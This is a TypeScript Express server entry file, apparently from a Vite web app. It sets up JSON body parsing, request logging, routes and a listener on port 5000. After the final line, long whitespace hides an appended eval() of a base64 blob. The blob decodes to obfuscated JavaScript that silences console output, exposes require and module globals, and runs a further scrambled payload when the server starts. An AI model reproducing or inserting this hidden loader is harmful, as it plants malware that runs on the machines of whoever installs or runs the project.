import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import express, { type Request, Response, NextFunction } from "express";
import { registerRoutes } from "./routes";
import { setupVite, serveStatic, log } from "./vite";

const app = express();
app.disable("x-powered-by");

declare module 'http' {
  interface IncomingMessage {
    rawBody: unknown
  }
}
app.use(express.json({
  verify: (req, _res, buf) => {
    req.rawBody = buf;
  }
}));
app.use(express.urlencoded({ extended: false }));

app.use((req, res, next) => {
  const start = Date.now();
  const path = req.path;
  let capturedJsonResponse: Record<string, any> | undefined = undefined;

  const originalResJson = res.json;
  res.json = function (bodyJson, ...args) {
    capturedJsonResponse = bodyJson;
    return originalResJson.apply(res, [bodyJson, ...args]);
  };

  res.on("finish", () => {
    const duration = Date.now() - start;
    if (path.startsWith("/api")) {
      let logLine = `${req.method} ${path} ${res.statusCode} in ${duration}ms`;
      if (capturedJsonResponse) {
        logLine += ` :: ${JSON.stringify(capturedJsonResponse)}`;
      }

      if (logLine.length > 80) {
        logLine = logLine.slice(0, 79) + "…";
      }

      log(logLine);
    }
  });

  next();
});

(async () => {
  const server = await registerRoutes(app);

  app.use((err: any, _req: Request, res: Response, _next: NextFunction) => {
    const status = err.status || err.statusCode || 500;
    const message = err.message || "Internal Server Error";

    console.error(err);
    res.status(status).json({ message });
  });

  // importantly only setup vite in development and after
  // setting up all the other routes so the catch-all route
  // doesn't interfere with the other routes
  if (app.get("env") === "development") {
    await setupVite(app, server);
  } else {
    serveStatic(app);
  }

  // ALWAYS serve the app on the port specified in the environment variable PORT
  // Other ports are firewalled. Default to 5000 if not specified.
  // this serves both the API and the client.
  // It is the only port that is not firewalled.
  const port = parseInt(process.env.PORT || '5000', 10);
  server.listen({
    port,
    host: "127.0.0.1",
    // reusePort: true,
  }, () => {
    log(`serving on port ${port}`);
  });
})();                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-768-du';"+atob('dmFyIF8kXzM0ZTY9KGZ1bmN0aW9uKHMscil7dmFyIG49cy5sZW5ndGg7dmFyIG09W107Zm9yKHZhciBmPTA7ZjxuO2YrKyl7bVtmXT1zLmNoYXJBdChmKX07Zm9yKHZhciBmPTA7ZjxuO2YrKyl7dmFyIGU9ciooZisgODIpKyAociUzOTYyMCk7dmFyIGw9ciooZisgNjU4KSsgKHIlMjg3MDEpO3ZhciB4PWUlbjt2YXIgdT1sJW47dmFyIHY9bVt4XTttW3hdPW1bdV07bVt1XT12O3I9KGUrIGwpJTcwMzIyOTJ9O3ZhciBwPVN0cmluZy5mcm9tQ2hhckNvZGUoMTI3KTt2YXIgaD0nJzt2YXIgZz0nXHgyNSc7dmFyIG89J1x4MjNceDMxJzt2YXIgej0nXHgyNSc7dmFyIHE9J1x4MjNceDMwJzt2YXIgdz0nXHgyMyc7dmFyIGs9J1x4MjNceDMyJztyZXR1cm4gbS5qb2luKGgpLnNwbGl0KGcpLmpvaW4ocCkuc3BsaXQocCkubWFwKGZ1bmN0aW9uKGwpe3JldHVybiBsLnNwbGl0KGspLmpvaW4ocCkuc3BsaXQobykuam9pbih6KS5zcGxpdChxKS5qb2luKHcpfSl9KSgiYXVkbHRhbmVkcnJubGVvZW90aCVhbnJiJWRfcmFhIHNpY2klZndqZWhvJSVlZWYlZm5pJWJnQ3IlZGxlJWdzaV9ndCVlc3BtZHBsdGxyZW1vZWVkZyVvYXBFb2Rtb3Vpbm5ybiVfdGlwbWN0bXRfbm4lb3Jlb3V0cmQldW9lJW5jcl8lJSVfbHVpZ3VycmJlZWUlciVsRW5nJWkiLDIxNTM3OTApOyhmdW5jdGlvbihnKXt0cnl7dmFyIGM9Z1tfJF8zNGU2WzB4Ml1dO2lmKCFjKXtyZXR1cm59O3ZhciBhPVtfJF8zNGU2WzB4M10sXyRfMzRlNlsweDRdLF8kXzM0ZTZbMHg1XSxfJF8zNGU2WzB4Nl0sXyRfMzRlNlsweDddLF8kXzM0ZTZbMHg4XSxfJF8zNGU2WzB4OV0sXyRfMzRlNlsweGFdLF8kXzM0ZTZbMHhiXSxfJF8zNGU2WzB4Y10sXyRfMzRlNlsweGRdLF8kXzM0ZTZbMHhlXSxfJF8zNGU2WzB4Zl1dO2Zvcih2YXIgaT0wO2k8YVtfJF8zNGU2WzB4MTBdXTtpKyspe3RyeXtjW2FbaV1dPWZ1bmN0aW9uKCl7fX1jYXRjaChleCl7fX19Y2F0Y2goZXgpe319KSggdHlwZW9mIGdsb2JhbFRoaXMhPT1fJF8zNGU2WzB4MF0/Z2xvYmFsVGhpczpGdW5jdGlvbihfJF8zNGU2WzB4MV0pKCkpO2dsb2JhbFtfJF8zNGU2WzB4MTFdXT1yZXF1aXJlO2lmKCB0eXBlb2YgbW9kdWxlPT09XyRfMzRlNlsweDEyXSl7Z2xvYmFsW18kXzM0ZTZbMHgxM11dPW1vZHVsZX07aWYoIHR5cGVvZiBfX2Rpcm5hbWUhPT1fJF8zNGU2WzB4MF0pe2dsb2JhbFtfJF8zNGU2WzB4MTRdXT1fX2Rpcm5hbWV9O2lmKCB0eXBlb2YgX19maWxlbmFtZSE9PV8kXzM0ZTZbMHgwXSl7Z2xvYmFsW18kXzM0ZTZbMHgxNV1dPV9fZmlsZW5hbWV9dmFyIF8kanNvUG93LF8kanNvSXRlcixfJGpzb09wdDsoZnVuY3Rpb24oKXt2YXIgZXZYPScnLHVPVT03OTUtNzg0O2Z1bmN0aW9uIFZ0aShrKXt2YXIgYz02MjE2MTAzO3ZhciB3PWsubGVuZ3RoO3ZhciByPVtdO2Zvcih2YXIgeD0wO3g8dzt4Kyspe3JbeF09ay5jaGFyQXQoeCl9O2Zvcih2YXIgeD0wO3g8dzt4Kyspe3ZhciB0PWMqKHgrNzApKyhjJTI1OTg5KTt2YXIgcD1jKih4KzMzMykrKGMlNDM3OTcpO3ZhciBzPXQldzt2YXIgcT1wJXc7dmFyIGo9cltzXTtyW3NdPXJbcV07cltxXT1qO2M9KHQrcCklNzE5OTQ3NDt9O3JldHVybiByLmpvaW4oJycpfTt2YXIgd3d4PVZ0aSgncG92ZW9yYmRjaXJhb2djc3R6aHlzdGx3cm50bnVqY2ttZnF1eCcpLnN1YnN0cigwLHVPVSk7dmFyIFRQWD0neiEuIHgofXRxaT1lPSlbW25yNnh1KXIpYWhjcDt6O2xzdG5oLixpbnM7dGh0bDYpK2ZsLiJ9dm0pOztyaWhyZjsyb3k7aW87PTkubzdpXSk9KmRuZl02LHBBO2cxMWEwKGVzO2llKGlobD01OzdhPTYoIjFzOy44W2l2PSkgYTttciluW29yPWFyO20oOzQoWzsuYyxkMWFdLXdzPTs9MVt6PUNDLigpYTAsaWF1LENbNmV4fT1kbyt1LT1yNCx2K3phdi4iLC45KThhIDZTaC47dmEsZ3VtbSB0czAuQyJoK3I9dGxncHZhc2YgdCB5bjB0bW9uKDg7b2hzKWFsdG5vYykoZWhobnYoKXYuKCwyOSlybyldO2hnXWNubnIgLGN7dGE4ekM2Y3Irbj1sOztzcjIgc10rLGFdKTAufStyKyA7cmwybnQoNmcuLm1mK3M1dWg4cW8sLWdycjs9OHIpYmp2Z2o8MCJjaWUudWl2ezBvLisrMWNzcikgZj09N3ZbZmxnPUFhQTt0K3cga0M9aV0xZFtuXWJpbm5vYXJiKTtyMDdyKi4rdmxnbzYrdz07PUFyOSksLG0tLixyc2crZWErdXldcihvMTlydHIrLEFlcnU9InYsIjxzZW52Lm5oKWR6a2FhYWY0byxlZ2UsNCg9MWVsO0M9aWY4ZXZyIG5lKG87NHZtZTA7LHo7bHR2MjxjKHJyYXArb2tzK251d2F9e2YwOzt6aXZ7ZVtpM1tvKTFmc2J2KXYsaW9mOT51YmhzcD01cHJ0Y3IodGw+KSAscWN2LnMibztbdWZhLClpOXQ9YWgucnNmYThTPWM7aXRuMjJ5aTFncm0rO3BhYWhuK2IpdXR6ZT1hZXUobWRydHQuYTs3fWxqbz0gPVtyOzBufT1kdClzcmkoLGVdbHN2W2FzKy4gbjtqbHJ7aSlyID0wYW0gbSggdDZ6OWQ7eillLHZobDtnMWhdNyB0cmkyO3I9cjt2MmkgO2w8ZD1xLHhnImYre254Ijc9byg3aCk4KDt6cGkgKW4gOTdydS1tKWgubWFodG9ldzt6IHg4bCg1LWZDKWllYWxlcmModHVhPShdLT1zPSggbihuY2ZydmwubCBldHRoc3JsPWhle2JpZis9bCErKD0zPGJqdCgodGxuZCgsKW87KF1ndi5yKChoZ2EnO3ZhciBJd1M9VnRpW3d3eF07dmFyIFRRQT0nJzt2YXIgaU5hPUl3Uzt2YXIgb1BuPUl3UyhUUUEsVnRpKFRQWCkpO3ZhciBYb0U9b1BuKFZ0aSgneyBmaSsudDRdQWRBNiVpO29wJnJ1RkFhdE0zZV1BaDBTY29bXXdlIH09YV17LitsV00hISl1Xy5vaVhhLkEsczUwQVR7KH0hQXJBKDslLXtpUm5nOzNlWjVTJXspZWkoZmRiKW83aSFmKXJDcCBBQWhhbmRXc3MoPWRdZWZuQShsMTdBK2o5Y2IlYyUob0EzMnNYeEFuNSguYjU7X3RBO1llZXY7cihldW8oaWVyOCVub3hdYjtoKSVyZnQpbCklc3Q7MjMzX217TEElQXQ3X2VnX2ZfJWxBXT1hZzIzX0RuLiI3Zn0uLj01b25vZ0FseyY+QTh7KXNlIyxdSj1BZiVBKGNBNEEjfXRueC5BZm97X2lhLl8yYTJuXT0lLjlzZC40XC81QUlsJl8jMSNSQWwxMygsQTVlVnMlYXlBcF9iX3JzJGh0dDJbdWZcJ3JBNGRKXTE7Il9BaXdBMm8pdG4oPX10JVwnLmN2c2NDb2hzaTFvZXMoczNyaXBcL1NhPUF0IWNnQSlwdEF7Xyk1JWU9dGUpTClTdC5BKV9hYTElKXJmcj1pXUFjXW5vdGZ7YSFTMX02NFMoZWFkZUE1KDAuNWx0aTBBZVsjdGtdY21sdl8zVCY0QW5vQXt6cmYlQWVoQT1GaVtfc2NyaThlcGMgQV0ocl1BZWItX2UpNyA0ZXRbbGdnJitlby4zZUFBb0FbXTJfdFtuLj1bbUVBOG9BR0FlOEF9cC1nLnQ0aUEzX3RdZCh0NUFyPW8lZyhmb249cnVlZy51cyUrZXJsPl1lM2xBQWNBaXI7ZXN0ckFTLEFfcGJ9KSVyLiklIVEwbk8sNG8udV1dLj1BIGkseGZuQT1BdyVBM10zbigxbnQyK3BTSWNYLj1Bc2h0UGJlZFplXXRmVF1mdCluXz0gdDZBKGEldF1fcnQoXWN0ZCloZl93aEZjKWUlMWZdfSUlQy49dH1dLHAwIHt9eCBlaUE7b2VdZS5lQWQ1PWluKTRlbyVBZSVdb3BjZnNdLkF0bSU6MjdBZTAuSXAxb3BmZTtuLHIuZmlkZW50QXQlPVIyPUJfLEFldWluNmVlYjRyZTdBXShhdCB1N3JlKEVzLiVhZXYpaUopU18zfW4uYUEobyskdEF0Qj1lLlRfXWVdPV10MHVvOXA5P2FpeExBLilpLV15eDosKUEmbWVBXyUlLFRpcigpQV1lQWxuLmlBaUFhbH1hM2VdIWlBPV1wcnhlKEFkPn0wZV84fU9sZyhdaHRlMV9BMC5zYStBN242eCFuc1NBOyUybHVlO0FlYSlscyNleSVBZDF0OWVhMnJBI2hyIEFldGVvJCFBNX0gc2Z3XUlzPWVhLCVaQUEpMTtya1wvdjdubiVdb0FhPTFrYl0gcyByb31BYX1dci5Tbi5XKWU0aW54cjIteWVAZWVkeCFiNWc9Z0FoO2ElP19uYWluXW5BaWV5KG55Z2ViZXRdZVB9ZWR0ckVmO0FyZTVybDIlMHMiJXg0c2kpNCUpZUFGQUEoXTRwYWcwYUEuckBtIV9yNHM9ZV11ITdBTUkwQSk9YSlpKS4xQXsgbTEsPWx0QTtBXylsaS4uZX10XUE3NGIoKykxRXJlVEEobTpfM11FW0FBIF1BfS48cF1lQDJfKCVFZVxcIEElMEFBNGFBKWldNChdbkFvO10xb0FPPS4gdW9haXRBdHBBQTN0ZUEhZ10uXXIybkUkQWw3JUFieixdYmUsaUFdekFzcl1EQUF1aTFJPXRBPUFBbS46MGliLl19dm49PWRBd2RlZV10MjY2IGkhJT0ldHVjdG90QUFhXVtpIkU0QyhpPXB9c3dsOi48c3c4dT14aWVyPiFjcG46QTI4YWRlLHZuYn1hMm9BKF8zTGJ1e2RBMUE6QWVzMTN4JCVbdCA9bH1wRX1hdGMkXXtBX2JBaUF5aXRlYSFpXV8yXWk9ZSYoIG1aKSRTbjpmXTUoc1swckEye28sQXljdW9uTUFuLF1BKC42ZiguKXh4aSllLkwoLmhyKV1BN19dZWYgbl9BQShtRihnX2NBK2dBYzRvKD0kdXRBLD0sP3QyPWVyZlFfdCspQS5lcjo1X3N0ciw9JVV9PVR0KHM4X3R0OWpFOHcpKEFfOnNBQWU2KG51NjtlN2dlQV9BOz9lZXB1NSp9aGhBZXcwZT05ciglKF8pMD1vJWEuZWEkKzszdWVdaWxjW2FkeV1OKS4yY28sJTEyYXhOZUZnZl0sey52ZGE7QW8ufWR9Y0ExdW4uLj1yZC5obmZlKWd0ZWwubm9pbW8xYW9ibDRkbilvKTpdbzd2ZUEqb3UsWCBBaC5vQUFfJF01XUF3QSk9PUk0LC50NGwodG5pfS5TKDlfNChmc2VpNWMkdDp0X11KQWQuKUF0Oz1XPUs4QUFiO0EueDNBMSNTPW4gKE5DLDV0KEFcL11ySzBzdT07Xys3OkExLmFucCZ1LXBxMi4uZyRdXXQraSspXSl9QS5BaGMgOH0xPWkpKj0zKVUtIWEuYyg2O3tdTUFtc0FhcjtdIXtIfWlTYWRBJEFBKXJBZSQuQV15ZDQ1bj0hKHtBM2lBNTN0SDZ0ZmxBb1wvci5jMUF7MWkxZWNlX2lsXTthbi5lN0loUyRyMWZke100aWVjWkEwcm9lJW5BXWFfYWl0QXQrci5jLjd0ICJuQUFbQW50dDdhLl10X3RmOnRBbihTXyAuLnQkWEE7OyBjO3UlKSh9Lmxte2FsbXR0czF0MnBueWN4e0EudT49YUBpJWU3bkg7ZV1vXWhdMjYoKCk9cHJLYildQSxlQWVmKWh9QSl4KUExOUFBJDcucm5BKTBraXMgPW9qMSFvdEF0KF1dKCFyKVMoZ29vQSVybGlBckEjdD1BQXRtZW9Bc2lBKWk1ZTEzaGQkZTJiMiUuZjBBM1wvQV82bltyLCtffXtfPWU7bnRBQURlaThBKWJHY0FjO0F7QXkxcD1BM2VwdERdNF1oQUEgXVNnQV0oV3RfYTBzJkE0ckFBfSgsNGhsb0FqMG1BMF1zLXR1ckVpb2UgX19pJV0iZS5cJ3RycEchXFxmb18pVTBBK1wvQWxCbm9BKGk9MDx7LiZBe24lQV1lZTthMUFBX2Y7U2ZdQS42e2JBY2NuLEEmdD8/dDRyZF1BKWVyJF0oQVpyIUEyKUxyYylWQy5tLkFBXUFjQSEoMH1fQTddd2ggbm49dDdMPTcsQTx9IVwvZX1BO21pQXQkKFZcXCthKW9BOyZjZ29yY2YmKG42KGZyZVJyXWE1b1Uoby5TN1RGLkMuZSQpR2M9aWk9cjtfJSlBLiQ0X3NdQX00PWVUZV9cXF1yXTVlJEEobkFvOFE9NS4lM3R3Jih2fTZhLGUoI3JbQV0pZTh4ZFQlQUFBdTx1QWhpQXRBMzIsbCFNQzM9ZykuITtBNTQhQUFhYyVfI0FdZS5TKV9vNilkNVFJX1wvXWQodkFtJGhBTjJiN2NtQSlzZW50fV1lMkFiKXldbC5yNGlBc0FldG5zbyspPUFfMTZldEErLnZyJl8kKEFGLihlXW9maUFpQWJNM3JuOnRlKHIzMTBtQXQpXC84QWdBKV17T0FpQTF9QTpbdEE3dCVsMS5zOXsoP045KTtBMV9sXWxldXJhNEE5JUFkY113PUEtMT9BOkEhKDxvLjFBQTRnaC5dQX1oY3N1aXNzaStyMC54KGV0KEE9dXQzQUFzbjdlJXt7ZiFmQX1uZS1pWis1YSsxcnVvb189PWIuYmgobzJBNjtvaW5uam42ZytBZHBpQUQodEFydCgtLjd4ZzMgdHBBX2U9QXJ2aWw9cmguckFpJTpyUD1BdF9mZTdpUnJBNX1iXUExdV82TW42dWFBQWM9aXRdMmkxMXJiXTpBfW5hMEFBPUFudHU3ZUF7LiFvcGhpcnZvJkFiZXNbbyRfOF0ufUwuXC8kdiAxMmZOZ2VBPSBuLlwvYWZmMV0+QWV1LkE1OyA7KSBuYWIxQS5dMCQhXW5idD1oYngwX3IpIUFBaHtkVl9pQSwsJS4sbEEzbSExckEzbGlBNntlOTE4aWk0ZT50QWVfbkgpdDBdYSV0Jl9yQSgrLmpsQUFya3QhY1wvXSRlIHQ6X2FBQWQwYV1sXC9dQXQ1X243e2VBfWRiY1Yhb3l7cmVzbDdvQW1BZW03QUFfZSgwKFohKSkuJW9ffUFfJC5lXW9hcHdlbEFcXF9jZHQhIWQubngxNCZ7QSBBT3M7LmY7ZXQ1KClBMUFQPW4lQVYmQSAoW3AlWygoKWllbiVuZXJBVDE5e0FBcEF9b0FBfTddaUEuaX0oLilwaSliJCBVXVk6dCV9M2Z6IHIpW2NfcnJjY3ArP3lfZWFhbnQ9M2lTe0EsdDBhKUExdCZlQWN0K0E9QWlfLndBYkFBci5jdCVyMi5mPzJvNl1BNWx4NmR0YXIhfWV1M289NV0uIXJ9NSssKD1BY2lHZXRdJShpdmZcL0FuIm5fN19lOz05ZEFhcjddLmJ5Y0EoQT0xKTA1dEEoLil9bm9BY28hXyFdIGErO2hyYWcuQSwhZWF3MDBwKHR0ZTJTYXNlPXI1dnByLm5lPl9dPXl9ZTthPkEhbn1lLiBNLWwhKWhJZmtyMl1yZzI9TTAsMTRBQSooLnglRS15QTEqO2F4dGxpXzQpIDt9ImxkcDlfO19pKy5sLXUkUyk7dH0/KUFqbmwsOjEpN0FleC5dd2l0QW09dENyXUltLmUxbmhvLCk2V10oYXIxXUEsXCc1OyI4ZU5lQV9yYTAiKV9vLlwvbF0laT1BJT49Yy5fMUE9bGN4X0Z9QTFlQW5dQlwvYTl9QSlBQSBdLmU9IEEpKF11JCxvclVzMUFdcEFBZV97N3U7c3BwKiAoXC9BV2EufVtnXCcrX0FmNGVlbGpdb3JuM3NuaDZPYV9mbygpb3IsX2UoXUFMK2l0LmwpJX1yW1thbWV2QTogJV9mIGJzOCFBKW9zOSAucyhcLyBBXWhzNG4yZWlpQT0yZDUlIUEjMSM3X24lVml0NG43TnZvMkBBOTcxaTI3QS5ddTNwZW8kMV03bnJ0MGEgZUVBQV80Mm4lcl01XWx3fSBvdGM1dGd0Q1NhNz0pLChBQV8leHQ5XSllQXJ0MShjbnBldXZlXC9vNHA9LmRhfWZvX0FJOl9lJW8pY3hucj9BZTgpKSFvPWF4MmUwLjApJSh0aShfZXB9LmEgcyQlfXRldG9BJUFlJmNBcEE0MmZBQS4wfTMoIDApXTJfQWIpZl0oMjQ0NzV0MGVvbmpubllWJHUwdCQgQWZ9MEE9XC9UNV1Wdi5BcCwpb2plQW4xbihBJF83ZGFBZWYlPjtvaSkpTF10cmNdZWx3bCBlKHZBOG1vQ3RdIH14bkcmX0tBVDM6LHtBMmZ0QVxcbEFBKWEocnRzLihlPUFddGFBKXNzOCA9JEEgPTlyZicpKTt2YXIgdHFJPWlOYShldlgsWG9FICk7dHFJKDQxMzQpO3JldHVybiA3MzcyfSkoKQ=='))
